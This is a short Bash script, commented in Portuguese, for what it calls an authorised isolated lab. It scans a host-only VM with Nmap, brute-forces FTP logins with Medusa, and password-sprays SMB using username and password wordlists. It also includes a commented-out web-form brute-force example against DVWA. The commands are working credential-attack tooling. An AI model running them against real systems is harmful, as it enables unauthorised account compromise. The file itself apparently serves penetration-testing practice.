#!/usr/bin/env bash
# Laboratório: brute force com Medusa (ambiente autorizado/isolado)
# Ajuste as variáveis antes de executar.

set -euo pipefail

TARGET="192.168.56.101"          # IP da VM alvo (host-only)
USERS_FILE="../wordlists/users.txt"
PASS_FILE="../wordlists/passwords.txt"

echo "[*] Alvo: ${TARGET}"

# 1) Reconhecimento básico
echo "[*] Reconhecimento com Nmap"
nmap -sV -sC -O -Pn "${TARGET}" -oN ../images/../nmap_scan.txt || true

# 2) Brute force FTP (porta 21)
echo "[*] Ataque de força bruta FTP"
medusa -h "${TARGET}" -U "${USERS_FILE}" -P "${PASS_FILE}" -M ftp -t 6

# 3) Brute force em formulário web (DVWA - exemplo)
# Ajuste o caminho/parametros conforme a instância do DVWA.
# Exemplo genérico (requer adaptação do módulo web-form):
# medusa -h "${TARGET}" -U "${USERS_FILE}" -P "${PASS_FILE}" -M web-form \
#   -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" \
#   -m FORM-DATA:"post?username=&password=&Login=Login"

echo "[*] (Exemplo DVWA comentado - adapte para o seu ambiente)"

# 4) Password spraying SMB (porta 445)
echo "[*] Password spraying SMB"
medusa -h "${TARGET}" -U "${USERS_FILE}" -P "${PASS_FILE}" -M smbnt -t 2

echo "[*] Concluído. Salve as evidências em ../images/"
